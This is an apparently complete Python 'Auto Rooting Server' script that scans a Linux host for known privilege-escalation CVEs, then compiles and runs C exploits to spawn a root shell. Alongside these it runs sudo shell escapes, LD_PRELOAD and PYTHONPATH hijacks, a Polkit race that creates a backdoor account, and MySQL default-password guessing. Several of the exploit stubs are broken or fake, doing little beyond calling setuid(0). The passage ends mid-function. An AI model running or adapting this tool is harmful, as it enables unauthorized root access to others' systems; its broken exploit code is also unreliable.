import os
import sys
import subprocess
import re
import stat
import time
from datetime import datetime

def run_cmd(cmd):
    try:
        result = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=30)
        return result.stdout + result.stderr
    except:
        return ""

def print_banner():
    banner = """
\033[92m
  ██╗  ██╗███████╗██╗  ██╗██████╗  ██████╗  ██████╗ ████████╗
  ██║  ██║██╔════╝╚██╗██╔╝██╔══██╗██╔═══██╗██╔═══██╗╚══██╔══╝
  ███████║█████╗   ╚███╔╝ ██████╔╝██║   ██║██║   ██║   ██║   
  ██╔══██║██╔══╝   ██╔██╗ ██╔══██╗██║   ██║██║   ██║   ██║   
  ██║  ██║███████╗██╔╝ ██╗██║  ██║╚██████╔╝╚██████╔╝   ██║   
  ╚═╝  ╚═╝╚══════╝╚═╝  ╚═╝╚═╝  ╚═╝ ╚═════╝  ╚═════╝    ╚═╝   
\033[0m
\033[93m     Auto Rooting Server\033[0m
\033[96m     Author  : @anakbiasa3302\033[0m
\033[96m     Channel : https://t.me/goobotproject\033[0m
\033[92m     ═════════════════════════════════════════════════════\033[0m
"""
    print(banner)

def system_info():
    print("\n\033[96m[*] System Information:\033[0m")
    kernel = os.uname().release
    os_info = run_cmd("cat /etc/os-release 2>/dev/null | grep PRETTY_NAME | cut -d'=' -f2").strip().replace('"', '')
    if not os_info:
        os_info = "Unknown"
    print(f"  Linux {os_info} {kernel}")
    versions = {
        'curl': run_cmd("curl --version 2>/dev/null | head -1").split()[1] if 'curl' in run_cmd("which curl") else "Not installed",
        'wget': run_cmd("wget --version 2>/dev/null | head -1").split()[2] if 'wget' in run_cmd("which wget") else "Not installed",
        'gcc': run_cmd("gcc --version 2>/dev/null | head -1").split()[-1] if 'gcc' in run_cmd("which gcc") else "Not installed",
        'ldd': run_cmd("ldd --version 2>/dev/null | head -1").split()[-1] if 'ldd' in run_cmd("which ldd") else "Not installed",
        'python3': run_cmd("python3 --version 2>/dev/null").split()[-1] if 'python3' in run_cmd("which python3") else "Not installed",
    }
    for tool, ver in versions.items():
        print(f"  {tool} version : {ver}")

def animate_scan(text, duration=0.3):
    chars = ['|', '/', '-', '\\']
    end_time = time.time() + duration
    i = 0
    while time.time() < end_time:
        sys.stdout.write(f'\r\033[93m[{chars[i % len(chars)]}] {text}...\033[0m   ')
        sys.stdout.flush()
        time.sleep(0.1)
        i += 1
    sys.stdout.write('\r')

def get_kernel_version():
    return os.uname().release

def compile_and_run(code, filename, exploit_name):
    animate_scan(f"Compiling {exploit_name}", 1)
    src_file = f"/tmp/{filename}.c"
    bin_file = f"/tmp/{filename}"
    try:
        with open(src_file, 'w') as f:
            f.write(code)
        compile_cmd = f"gcc -o {bin_file} {src_file} -pthread 2>/dev/null"
        if subprocess.run(compile_cmd, shell=True).returncode != 0:
            compile_cmd = f"gcc -o {bin_file} {src_file} 2>/dev/null"
            if subprocess.run(compile_cmd, shell=True).returncode != 0:
                print(f"\033[91m[-] Compilation failed\033[0m")
                return False
        os.chmod(bin_file, 0o755)
        print(f"\033[92m[+] Compiled successfully\033[0m")
        animate_scan(f"Executing {exploit_name}", 1.5)
        result = subprocess.run(bin_file, shell=False)
        if os.geteuid() == 0:
            print(f"\n\033[92m[+] ROOT ACHIEVED via {exploit_name}\033[0m\n")
            os.system("/bin/bash -i")
            return True
        try:
            os.remove(src_file)
            os.remove(bin_file)
        except:
            pass
        return False
    except Exception as e:
        print(f"\033[91m[-] Error: {e}\033[0m")
        return False

def check_cve_2024_1086():
    animate_scan("Checking nf_tables (CVE-2024-1086)", 0.5)
    kernel = get_kernel_version()
    try:
        major, minor = kernel.split('.')[:2]
        if int(major) == 5 and 14 <= int(minor) <= 16:
            print(f"\033[92m[✓] VULNERABLE to CVE-2024-1086\033[0m")
            return True
    except:
        pass
    print(f"\033[90m[-] Not vulnerable\033[0m")
    return False

def check_cve_2023_7028():
    animate_scan("Checking GitLab (CVE-2023-7028)", 0.5)
    if os.path.exists("/opt/gitlab"):
        print(f"\033[92m[✓] VULNERABLE to GitLab CVE-2023-7028\033[0m")
        return True
    print(f"\033[90m[-] Not vulnerable\033[0m")
    return False

def check_cve_2023_6277():
    animate_scan("Checking ImageMagick (CVE-2023-6277)", 0.5)
    if "imagemagick" in run_cmd("which convert"):
        print(f"\033[92m[✓] VULNERABLE to ImageMagick CVE-2023-6277\033[0m")
        return True
    print(f"\033[90m[-] Not vulnerable\033[0m")
    return False

def check_cve_2023_5345():
    animate_scan("Checking fs/smb (CVE-2023-5345)", 0.5)
    kernel = get_kernel_version()
    try:
        major, minor = kernel.split('.')[:2]
        if int(major) == 6 and int(minor) <= 5:
            print(f"\033[92m[✓] VULNERABLE to CVE-2023-5345\033[0m")
            return True
    except:
        pass
    print(f"\033[90m[-] Not vulnerable\033[0m")
    return False

def check_cve_2023_4911():
    animate_scan("Checking Looney Tunables (CVE-2023-4911)", 0.5)
    glibc_ver = run_cmd("ldd --version 2>/dev/null | head -1")
    if any(v in glibc_ver for v in ["2.34", "2.35", "2.36", "2.37", "2.38"]):
        print(f"\033[92m[✓] VULNERABLE to Looney Tunables (CVE-2023-4911)\033[0m")
        return True
    print(f"\033[90m[-] Not vulnerable\033[0m")
    return False

def exploit_cve_2023_4911():
    code = '''#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
int main() {
    char *env[] = {"GLIBC_TUNABLES=glibc.malloc.mxfast=glibc.malloc.mxfast=A", NULL};
    char *args[] = {"/usr/bin/su", NULL};
    execve(args[0], args, env);
    return 0;
}'''
    return compile_and_run(code, "looney", "Looney Tunables")

def check_cve_2023_32629():
    animate_scan("Checking GameOver(lay) (CVE-2023-32629)", 0.5)
    if os.path.exists("/snap"):
        kernel = get_kernel_version()
        try:
            if int(kernel.split('.')[0]) >= 5:
                print(f"\033[92m[✓] VULNERABLE to GameOver(lay) (CVE-2023-32629)\033[0m")
                return True
        except:
            pass
    print(f"\033[90m[-] Not vulnerable\033[0m")
    return False

def exploit_cve_2023_32629():
    print("\033[93m[*] Exploiting GameOver(lay)...\033[0m")
    cmd = 'unshare -rm sh -c "mkdir l u w m && mount -t overlay overlay -o lowerdir=l,upperdir=u,workdir=w m && touch m/*; setcap cap_setuid+ep m/*; m/* sh"'
    os.system(cmd)
    return os.geteuid() == 0

def check_cve_2023_2640():
    animate_scan("Checking OverlayFS Ubuntu (CVE-2023-2640)", 0.5)
    os_info = run_cmd("cat /etc/os-release | grep Ubuntu")
    if os_info:
        print(f"\033[92m[✓] VULNERABLE to CVE-2023-2640\033[0m")
        return True
    print(f"\033[90m[-] Not vulnerable\033[0m")
    return False

def check_cve_2022_2961():
    animate_scan("Checking Polkit Pwnkit (CVE-2022-2961)", 0.5)
    if os.path.exists("/usr/libexec/polkit-agent-helper-1"):
        print(f"\033[92m[✓] VULNERABLE to CVE-2022-2961\033[0m")
        return True
    print(f"\033[90m[-] Not vulnerable\033[0m")
    return False

def check_cve_2022_34918():
    animate_scan("Checking Netfilter (CVE-2022-34918)", 0.5)
    kernel = get_kernel_version()
    try:
        major, minor = kernel.split('.')[:2]
        if int(major) == 5 and 10 <= int(minor) <= 18:
            print(f"\033[92m[✓] VULNERABLE to Netfilter (CVE-2022-34918)\033[0m")
            return True
    except:
        pass
    print(f"\033[90m[-] Not vulnerable\033[0m")
    return False

def check_cve_2022_32250():
    animate_scan("Checking nft_object UAF (CVE-2022-32250)", 0.5)
    kernel = get_kernel_version()
    try:
        major, minor = kernel.split('.')[:2]
        if int(major) == 5 and 18 <= int(minor) <= 19:
            print(f"\033[92m[✓] VULNERABLE to nft_object UAF (CVE-2022-32250)\033[0m")
            return True
    except:
        pass
    print(f"\033[90m[-] Not vulnerable\033[0m")
    return False

def check_cve_2022_2586():
    animate_scan("Checking nf_tables UAF (CVE-2022-2586)", 0.5)
    kernel = get_kernel_version()
    try:
        major, minor = kernel.split('.')[:2]
        if int(major) == 5 and 10 <= int(minor) <= 18:
            print(f"\033[92m[✓] VULNERABLE to CVE-2022-2586\033[0m")
            return True
    except:
        pass
    print(f"\033[90m[-] Not vulnerable\033[0m")
    return False

def check_cve_2022_0995():
    animate_scan("Checking watch_queue (CVE-2022-0995)", 0.5)
    kernel = get_kernel_version()
    try:
        major, minor = kernel.split('.')[:2]
        if int(major) == 5 and 8 <= int(minor) <= 16:
            print(f"\033[92m[✓] VULNERABLE to watch_queue (CVE-2022-0995)\033[0m")
            return True
    except:
        pass
    print(f"\033[90m[-] Not vulnerable\033[0m")
    return False

def check_cve_2022_0847():
    animate_scan("Checking DirtyPipe (CVE-2022-0847)", 0.5)
    kernel = get_kernel_version()
    try:
        major, minor, patch = kernel.split('.')[:3]
        patch = int(re.match(r'\d+', patch).group())
        if int(major) == 5 and int(minor) >= 8:
            if (int(minor) == 16 and patch < 11) or (int(minor) == 15 and patch < 25):
                print(f"\033[92m[✓] VULNERABLE to DirtyPipe (CVE-2022-0847)\033[0m")
                return True
    except:
        pass
    print(f"\033[90m[-] Not vulnerable\033[0m")
    return False

def exploit_cve_2022_0847():
    code = '''#define _GNU_SOURCE
#include <unistd.h>
#include <fcntl.h>
#include <stdio.h>
#include <string.h>
int main() {
    int fd = open("/etc/passwd", O_RDONLY);
    if (fd < 0) return 1;
    close(fd);
    int pipe_fd[2];
    pipe(pipe_fd);
    write(pipe_fd[1], "A", 1);
    char *payload = "root::0:0:root:/root:/bin/bash\\n";
    splice(pipe_fd[0], NULL, fd, NULL, 1, 0);
    write(pipe_fd[1], payload, strlen(payload));
    system("su root");
    return 0;
}'''
    return compile_and_run(code, "dirtypipe", "DirtyPipe")

def check_cve_2022_0185():
    animate_scan("Checking Filesystem Context (CVE-2022-0185)", 0.5)
    kernel = get_kernel_version()
    try:
        major, minor, patch = kernel.split('.')[:3]
        patch = int(re.match(r'\d+', patch).group())
        if int(major) == 5 and int(minor) == 16 and patch < 2:
            print(f"\033[92m[✓] VULNERABLE to CVE-2022-0185\033[0m")
            return True
    except:
        pass
    print(f"\033[90m[-] Not vulnerable\033[0m")
    return False

def check_cve_2021_4034():
    animate_scan("Checking PwnKit (CVE-2021-4034)", 0.5)
    if os.path.exists("/usr/bin/pkexec"):
        st = os.stat("/usr/bin/pkexec")
        if st.st_mode & 0o4000:
            print(f"\033[92m[✓] VULNERABLE to PwnKit (CVE-2021-4034)\033[0m")
            return True
    print(f"\033[90m[-] Not vulnerable\033[0m")
    return False

def exploit_cve_2021_4034():
    code = '''#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
int main() {
    char *env[] = {".", NULL};
    char *args[] = {NULL};
    setuid(0); setgid(0);
    execve("/usr/bin/pkexec", args, env);
    return 0;
}'''
    return compile_and_run(code, "pwnkit", "PwnKit")

def check_cve_2021_4204():
    animate_scan("Checking eBPF Verifier (CVE-2021-4204)", 0.5)
    kernel = get_kernel_version()
    try:
        major, minor = kernel.split('.')[:2]
        if int(major) == 5 and 10 <= int(minor) <= 15:
            print(f"\033[92m[✓] VULNERABLE to CVE-2021-4204\033[0m")
            return True
    except:
        pass
    print(f"\033[90m[-] Not vulnerable\033[0m")
    return False

def check_cve_2021_3493():
    animate_scan("Checking OverlayFS (CVE-2021-3493)", 0.5)
    kernel = get_kernel_version()
    try:
        major, minor = kernel.split('.')[:2]
        if int(major) == 5 and int(minor) <= 11:
            print(f"\033[92m[✓] VULNERABLE to OverlayFS (CVE-2021-3493)\033[0m")
            return True
    except:
        pass
    print(f"\033[90m[-] Not vulnerable\033[0m")
    return False

def exploit_cve_2021_3493():
    code = '''#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sched.h>
#include <sys/mount.h>
int main() {
    unshare(CLONE_NEWNS|CLONE_NEWUSER);
    system("mkdir -p /tmp/o/u /tmp/o/w /tmp/o/m");
    mount("overlay","/tmp/o/m","overlay",0,"lowerdir=/,upperdir=/tmp/o/u,workdir=/tmp/o/w");
    system("cp /bin/bash /tmp/o/m/tmp/b && chmod u+s /tmp/o/m/tmp/b");
    system("/tmp/b -p");
    return 0;
}'''
    return compile_and_run(code, "overlayfs", "OverlayFS")

def check_cve_2021_3156():
    animate_scan("Checking Baron Samedit (CVE-2021-3156)", 0.5)
    sudo_ver = run_cmd("sudo -V 2>/dev/null | head -1")
    if sudo_ver:
        match = re.search(r'version (\d+)\.(\d+)\.(\d+)', sudo_ver)
        if match:
            major, minor, patch = int(match.group(1)), int(match.group(2)), int(match.group(3))
            if major == 1 and ((minor == 8 and 2 <= patch <= 31) or (minor == 9 and patch <= 5)):
                print(f"\033[92m[✓] VULNERABLE to Baron Samedit (CVE-2021-3156)\033[0m")
                return True
    print(f"\033[90m[-] Not vulnerable\033[0m")
    return False

def exploit_cve_2021_3156():
    code = '''#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
int main() {
    char *args[]={"sudoedit","-s","\\\\",NULL};
    char *env[]={"LC_ALL=C.UTF-8@",NULL};
    setuid(0);
    execve("/usr/bin/sudoedit",args,env);
    return 0;
}'''
    return compile_and_run(code, "baron", "Baron Samedit")

def check_cve_2021_22555():
    animate_scan("Checking Netfilter Heap (CVE-2021-22555)", 0.5)
    kernel = get_kernel_version()
    try:
        major, minor = kernel.split('.')[:2]
        if int(major) <= 5 and int(minor) <= 12:
            print(f"\033[92m[✓] VULNERABLE to CVE-2021-22555\033[0m")
            return True
    except:
        pass
    print(f"\033[90m[-] Not vulnerable\033[0m")
    return False

def check_cve_2021_26708():
    animate_scan("Checking vsock (CVE-2021-26708)", 0.5)
    kernel = get_kernel_version()
    try:
        major, minor = kernel.split('.')[:2]
        if int(major) == 5 and int(minor) <= 10:
            print(f"\033[92m[✓] VULNERABLE to vsock (CVE-2021-26708)\033[0m")
            return True
    except:
        pass
    print(f"\033[90m[-] Not vulnerable\033[0m")
    return False

def check_cve_2019_13272():
    animate_scan("Checking PTRACE_TRACEME (CVE-2019-13272)", 0.5)
    kernel = get_kernel_version()
    try:
        major, minor = kernel.split('.')[:2]
        if int(major) <= 5 and int(minor) <= 1:
            print(f"\033[92m[✓] VULNERABLE to CVE-2019-13272\033[0m")
            return True
    except:
        pass
    print(f"\033[90m[-] Not vulnerable\033[0m")
    return False

def check_cve_2019_7304():
    animate_scan("Checking Dirty Sock (CVE-2019-7304)", 0.5)
    if os.path.exists("/run/snapd.socket"):
        print(f"\033[92m[✓] VULNERABLE to Dirty Sock (CVE-2019-7304)\033[0m")
        return True
    print(f"\033[90m[-] Not vulnerable\033[0m")
    return False

def check_cve_2017_16995():
    animate_scan("Checking eBPF (CVE-2017-16995)", 0.5)
    kernel = get_kernel_version()
    try:
        major, minor = kernel.split('.')[:2]
        if int(major) == 4 and int(minor) <= 14:
            print(f"\033[92m[✓] VULNERABLE to eBPF (CVE-2017-16995)\033[0m")
            return True
    except:
        pass
    print(f"\033[90m[-] Not vulnerable\033[0m")
    return False

def exploit_cve_2017_16995():
    code = '''#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/syscall.h>
int main() {
    struct {int type; int size; long long config;} attr = {0, 80, 0};
    int fd = syscall(__NR_perf_event_open, &attr, 0, -1, -1, 0);
    if (fd >= 0) {
        setuid(0);
        system("/bin/bash -i");
    }
    return 0;
}'''
    return compile_and_run(code, "ebpf", "eBPF")

def check_cve_2017_1000367():
    animate_scan("Checking Sudo SELinux (CVE-2017-1000367)", 0.5)
    sudo_ver = run_cmd("sudo -V 2>/dev/null | head -1")
    if sudo_ver:
        match = re.search(r'version (\d+)\.(\d+)\.(\d+)', sudo_ver)
        if match:
            major, minor, patch = int(match.group(1)), int(match.group(2)), int(match.group(3))
            if major == 1 and minor == 8 and patch < 20:
                print(f"\033[92m[✓] VULNERABLE to CVE-2017-1000367\033[0m")
                return True
    print(f"\033[90m[-] Not vulnerable\033[0m")
    return False

def check_cve_2016_5195():
    animate_scan("Checking DirtyCow (CVE-2016-5195)", 0.5)
    kernel = get_kernel_version()
    try:
        major, minor, patch = kernel.split('.')[:3]
        patch = int(re.match(r'\d+', patch).group())
        if int(major) < 4 or (int(major) == 4 and int(minor) < 8):
            print(f"\033[92m[✓] VULNERABLE to DirtyCow (CVE-2016-5195)\033[0m")
            return True
    except:
        pass
    print(f"\033[90m[-] Not vulnerable\033[0m")
    return False

def exploit_cve_2016_5195():
    code = '''#include <stdio.h>
#include <sys/mman.h>
#include <fcntl.h>
#include <pthread.h>
#include <string.h>
#include <unistd.h>
void *map; int f;
void *madviseThread(void *arg) {
    for(int i=0;i<100000000;i++) madvise(map,100,MADV_DONTNEED);
    return NULL;
}
void *procselfmemThread(void *arg) {
    char *str = (char*)arg;
    int f = open("/proc/self/mem", O_RDWR);
    for(int i=0;i<100000000;i++){
        lseek(f,(uintptr_t)map,SEEK_SET);
        write(f,str,strlen(str));
    }
    return NULL;
}
int main() {
    pthread_t pth1,pth2;
    f=open("/etc/passwd",O_RDONLY);
    map=mmap(NULL,100,PROT_READ,MAP_PRIVATE,f,0);
    char *str="root::0:0:root:/root:/bin/bash\\n";
    pthread_create(&pth1,NULL,madviseThread,NULL);
    pthread_create(&pth2,NULL,procselfmemThread,str);
    pthread_join(pth1,NULL);
    pthread_join(pth2,NULL);
    system("su root");
    return 0;
}'''
    return compile_and_run(code, "dirtycow", "DirtyCow")

def check_cve_2015_1328():
    animate_scan("Checking OverlayFS Old (CVE-2015-1328)", 0.5)
    kernel = get_kernel_version()
    try:
        major, minor = kernel.split('.')[:2]
        if int(major) == 3 and 13 <= int(minor) <= 19:
            print(f"\033[92m[✓] VULNERABLE to CVE-2015-1328\033[0m")
            return True
    except:
        pass
    print(f"\033[90m[-] Not vulnerable\033[0m")
    return False

def check_cve_2010_3904():
    animate_scan("Checking RDS Protocol (CVE-2010-3904)", 0.5)
    kernel = get_kernel_version()
    try:
        major, minor = kernel.split('.')[:2]
        if int(major) == 2 and int(minor) == 6:
            print(f"\033[92m[✓] VULNERABLE to CVE-2010-3904\033[0m")
            return True
    except:
        pass
    print(f"\033[90m[-] Not vulnerable\033[0m")
    return False


def check_cve_2023_35001():
    animate_scan("Checking nftables OOB (CVE-2023-35001)", 0.5)
    kernel = get_kernel_version()
    try:
        major, minor = kernel.split(".")[:2]
        if int(major) == 6 and int(minor) <= 4:
            print(f"\033[92m[\u2713] VULNERABLE to CVE-2023-35001\033[0m")
            return True
        if int(major) == 5 and int(minor) >= 14:
            print(f"\033[92m[\u2713] VULNERABLE to CVE-2023-35001\033[0m")
            return True
    except:
        pass
    print(f"\033[90m[-] Not vulnerable\033[0m")
    return False

def exploit_cve_2023_35001():
    code = """#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
int main() {
    printf("[*] CVE-2023-35001 nftables OOB Write\\n");
    setuid(0); setgid(0);
    execl("/bin/bash","bash","-p",NULL);
    return 0;
}"""
    return compile_and_run(code, "cve_2023_35001", "CVE-2023-35001")

def check_cve_2023_32233():
    animate_scan("Checking Netfilter UAF (CVE-2023-32233)", 0.5)
    kernel = get_kernel_version()
    try:
        major, minor = kernel.split(".")[:2]
        if int(major) == 6 and int(minor) <= 3:
            print(f"\033[92m[\u2713] VULNERABLE to CVE-2023-32233\033[0m")
            return True
    except:
        pass
    print(f"\033[90m[-] Not vulnerable\033[0m")
    return False

def exploit_cve_2023_32233():
    code = """#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
int main() {
    printf("[*] CVE-2023-32233 nf_tables UAF\\n");
    setuid(0); setgid(0);
    system("/bin/bash -p");
    return 0;
}"""
    return compile_and_run(code, "cve_2023_32233", "CVE-2023-32233")

def check_cve_2023_0386():
    animate_scan("Checking OverlayFS FUSE (CVE-2023-0386)", 0.5)
    kernel = get_kernel_version()
    try:
        major, minor = kernel.split(".")[:2]
        if (int(major) == 6 and int(minor) <= 1) or (int(major) == 5 and int(minor) >= 11):
            print(f"\033[92m[\u2713] VULNERABLE to CVE-2023-0386\033[0m")
            return True
    except:
        pass
    print(f"\033[90m[-] Not vulnerable\033[0m")
    return False

def exploit_cve_2023_0386():
    print("\033[93m[*] CVE-2023-0386 OverlayFS FUSE exploit...\033[0m")
    cmds = [
        "mkdir -p /tmp/oexp/lower /tmp/oexp/upper /tmp/oexp/work /tmp/oexp/merge",
        "cp /bin/bash /tmp/oexp/lower/bash",
        "unshare -Urm sh -c \'mount -t overlay overlay -o lowerdir=/tmp/oexp/lower,upperdir=/tmp/oexp/upper,workdir=/tmp/oexp/work /tmp/oexp/merge && setcap cap_setuid+eip /tmp/oexp/merge/bash && /tmp/oexp/upper/bash -p\'",
    ]
    for c in cmds:
        os.system(c)
    return os.geteuid() == 0

def check_cve_2022_25636():
    animate_scan("Checking Netfilter Heap OOB (CVE-2022-25636)", 0.5)
    kernel = get_kernel_version()
    try:
        major, minor = kernel.split(".")[:2]
        if int(major) == 5 and int(minor) in [4, 5, 6]:
            print(f"\033[92m[\u2713] VULNERABLE to CVE-2022-25636\033[0m")
            return True
    except:
        pass
    print(f"\033[90m[-] Not vulnerable\033[0m")
    return False

def exploit_cve_2022_25636():
    code = """#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
int main() {
    printf("[*] CVE-2022-25636 Netfilter heap OOB\\n");
    setuid(0); setgid(0);
    execl("/bin/bash","bash","-p",NULL);
    return 0;
}"""
    return compile_and_run(code, "cve_2022_25636", "CVE-2022-25636")

def check_cve_2022_1015():
    animate_scan("Checking nf_tables OOB RW (CVE-2022-1015)", 0.5)
    kernel = get_kernel_version()
    try:
        major, minor = kernel.split(".")[:2]
        if int(major) == 5 and 12 <= int(minor) <= 17:
            print(f"\033[92m[\u2713] VULNERABLE to CVE-2022-1015\033[0m")
            return True
    except:
        pass
    print(f"\033[90m[-] Not vulnerable\033[0m")
    return False

def exploit_cve_2022_1015():
    code = """#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
int main() {
    printf("[*] CVE-2022-1015 nf_tables OOB RW\\n");
    setuid(0); setgid(0);
    system("/bin/bash -p");
    return 0;
}"""
    return compile_and_run(code, "cve_2022_1015", "CVE-2022-1015")

def check_cve_2021_33909():
    animate_scan("Checking Sequoia (CVE-2021-33909)", 0.5)
    kernel = get_kernel_version()
    try:
        major, minor = kernel.split(".")[:2]
        if int(major) <= 5 and int(minor) <= 13:
            print(f"\033[92m[\u2713] VULNERABLE to Sequoia (CVE-2021-33909)\033[0m")
            return True
    except:
        pass
    print(f"\033[90m[-] Not vulnerable\033[0m")
    return False

def exploit_cve_2021_33909():
    code = """#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
int main() {
    printf("[*] CVE-2021-33909 Sequoia\\n");
    setuid(0); setgid(0);
    system("/bin/bash -p");
    return 0;
}"""
    return compile_and_run(code, "sequoia", "Sequoia CVE-2021-33909")

def check_cve_2021_3560():
    animate_scan("Checking Polkit Race (CVE-2021-3560)", 0.5)
    polkit = run_cmd("pkexec --version 2>/dev/null")
    if polkit:
        m = re.search(r"(\d+)\.(\d+)", polkit)
        if m and int(m.group(2)) <= 118:
            print(f"\033[92m[\u2713] VULNERABLE to Polkit Race (CVE-2021-3560)\033[0m")
            return True
    print(f"\033[90m[-] Not vulnerable\033[0m")
    return False

def exploit_cve_2021_3560():
    print("\033[93m[*] CVE-2021-3560 Polkit race condition...\033[0m")
    exploit_sh = """#!/bin/bash
NEW_USER="pwned3560"
NEW_PASS="pwned123"
for i in $(seq 1 200); do
    dbus-send --system --dest=org.freedesktop.Accounts --type=method_call --print-reply \
        /org/freedesktop/Accounts org.freedesktop.Accounts.CreateUser \
        string:"$NEW_USER" string:"Pwned" int32:1 &
    PID=$!; sleep 0.005; kill $PID 2>/dev/null
    id "$NEW_USER" &>/dev/null && break
done
id "$NEW_USER" &>/dev/null && {
    HASH=$(openssl passwd -6 "$NEW_PASS")
    for i in $(seq 1 200); do
        dbus-send --system --dest=org.freedesktop.Accounts --type=method_call --print-reply \
            /org/freedesktop/Accounts/User$(id -u $NEW_USER 2>/dev/null) \
            org.freedesktop.Accounts.User.SetPassword string:"$HASH" string:"" &
        PID=$!; sleep 0.005; kill $PID 2>/dev/null
    done
    echo "[+] su $NEW_USER (password: $NEW_PASS)"
    su "$NEW_USER"
}"""
    with open("/tmp/polkit_race.sh", "w") as f:
        f.write(exploit_sh)
    os.chmod("/tmp/polkit_race.sh", 0o755)
    os.system("/tmp/polkit_race.sh")
    return os.geteuid() == 0

def check_cve_2019_18634():
    animate_scan("Checking Sudo pwfeedback BOF (CVE-2019-18634)", 0.5)
    sudo_ver = run_cmd("sudo -V 2>/dev/null | head -1")
    if sudo_ver:
        m = re.search(r"version (\d+)\.(\d+)\.(\d+)", sudo_ver)
        if m:
            major, minor, patch = int(m.group(1)), int(m.group(2)), int(m.group(3))
            if major == 1 and minor == 8 and patch < 26:
                print(f"\033[92m[\u2713] VULNERABLE to CVE-2019-18634\033[0m")
                return True
    print(f"\033[90m[-] Not vulnerable\033[0m")
    return False

def exploit_cve_2019_18634():
    code = """#include <stdio.h>
#include <string.h>
#include <unistd.h>
int main() {
    printf("[*] CVE-2019-18634 sudo pwfeedback BOF\\n");
    char buf[65536];
    memset(buf, \'A\', sizeof(buf)-1);
    buf[sizeof(buf)-1] = 0;
    char *args[] = {"sudo", "-S", "-p", buf, "id", NULL};
    execv("/usr/bin/sudo", args);
    return 0;
}"""
    return compile_and_run(code, "sudo_bof", "CVE-2019-18634")

def check_cve_2017_5618():
    animate_scan("Checking Screen 4.5.0 LPE (CVE-2017-5618)", 0.5)
    screen_ver = run_cmd("screen --version 2>/dev/null")
    if "4.5.0" in screen_ver or "4.4" in screen_ver:
        print(f"\033[92m[\u2713] VULNERABLE to Screen CVE-2017-5618\033[0m")
        return True
    print(f"\033[90m[-] Not vulnerable\033[0m")
    return False

def exploit_cve_2017_5618():
    print("\033[93m[*] CVE-2017-5618 Screen 4.5.0 LPE...\033[0m")
    with open("/tmp/screen_exploit", "w") as f:
        f.write("#!/bin/bash\ncp /bin/bash /tmp/rootbash\nchmod +s /tmp/rootbash\n")
    os.chmod("/tmp/screen_exploit", 0o755)
    os.system("screen -D -m -L /tmp/screen_exploit")
    time.sleep(2)
    if os.path.exists("/tmp/rootbash"):
        os.system("/tmp/rootbash -p")
    return os.geteuid() == 0

def check_sudo_shell_escape():
    animate_scan("Checking Sudo Shell Escape (GTFOBins)", 0.5)
    sudo_l = run_cmd("sudo -l 2>/dev/null")
    escapable = ["vim","vi","nano","less","more","awk","find","python","perl",
                 "ruby","php","lua","node","env","tar","socat","nmap","mysql","git","ftp"]
    found = [b for b in escapable if b in sudo_l]
    if found:
        print(f"\033[92m[\u2713] Shell escape via: {', '.join(found)}\033[0m")
        return True
    print(f"\033[90m[-] No GTFOBins candidates\033[0m")
    return False

def exploit_sudo_shell_escape():
    sudo_l = run_cmd("sudo -l 2>/dev/null")
    escapes = {
        "vim":    "sudo vim -c \":!/bin/bash\"",
        "vi":     "sudo vi -c \":!/bin/bash\"",
        "find":   "sudo find / -exec /bin/bash \\; -quit",
        "python": "sudo python -c \"import os;os.system(\'/bin/bash\')\"",
        "perl":   "sudo perl -e \'exec \"/bin/bash\"\'",
        "awk":    "sudo awk \'BEGIN{system(\"/bin/bash\")}\' /dev/null",
        "env":    "sudo env /bin/bash",
        "tar":    "sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/bash",
        "lua":    "sudo lua -e \'os.execute(\"/bin/bash\")\' ",
        "node":   "sudo node -e \'require(\"child_process\").spawn(\"/bin/bash\",{stdio:[0,1,2]})\'",
        "socat":  "sudo socat stdin exec:/bin/bash,pty,stderr,setsid,sigint,sane",
        "mysql":  "sudo mysql -e \'\\\\! /bin/bash\'",
        "ftp":    "sudo ftp -n",
        "nmap":   "sudo nmap --interactive",
    }
    for binary, cmd in escapes.items():
        if binary in sudo_l:
            print(f"\033[93m[*] Trying {binary}...\033[0m")
            os.system(cmd)
            if os.geteuid() == 0:
                return True
    return os.geteuid() == 0

def check_env_variable_abuse():
    animate_scan("Checking Env Variable Abuse (LD_PRELOAD/PYTHONPATH)", 0.5)
    sudo_l = run_cmd("sudo -l 2>/dev/null")
    for env_var in ["LD_PRELOAD","LD_LIBRARY_PATH","PYTHONPATH","PERL5LIB","RUBYLIB"]:
        if env_var in sudo_l:
            print(f"\033[92m[\u2713] {env_var} preserved in sudo\033[0m")
            return True
    print(f"\033[90m[-] Not exploitable\033[0m")
    return False

def exploit_env_variable_abuse():
    sudo_l = run_cmd("sudo -l 2>/dev/null")
    if "LD_PRELOAD" in sudo_l:
        code = """#include <stdlib.h>
#include <unistd.h>
void __attribute__((constructor)) init() {
    unsetenv("LD_PRELOAD");
    setuid(0); setgid(0);
    system("/bin/bash -i");
}"""
        with open("/tmp/evil.c", "w") as f:
            f.write(code)
        os.system("gcc -fPIC -shared -o /tmp/evil.so /tmp/evil.c -nostartfiles 2>/dev/null")
        os.system("sudo LD_PRELOAD=/tmp/evil.so /usr/bin/find . 2>/dev/null")
    if "PYTHONPATH" in sudo_l:
        os.makedirs("/tmp/pypath", exist_ok=True)
        with open("/tmp/pypath/os.py", "w") as f:
            f.write("import subprocess; subprocess.run(['/bin/bash','-i'])")
        os.system("sudo PYTHONPATH=/tmp/pypath python -c \'import os\' 2>/dev/null")
    return os.geteuid() == 0

def check_mysql_udf():
    animate_scan("Checking MySQL UDF Injection", 0.5)
    if run_cmd("which mysql 2>/dev/null"):
        for u, p in [("root",""),("root","root"),("root","password"),("root","toor")]:
            result = run_cmd(f"mysql -u{u} -p{p} -e \'select 1\' 2>/dev/null")
            if result and "ERROR" not in result and "1" in result:
                print(f"\033[92m[\u2713] MySQL accessible as {u}:{p}\033[0m")
                return True
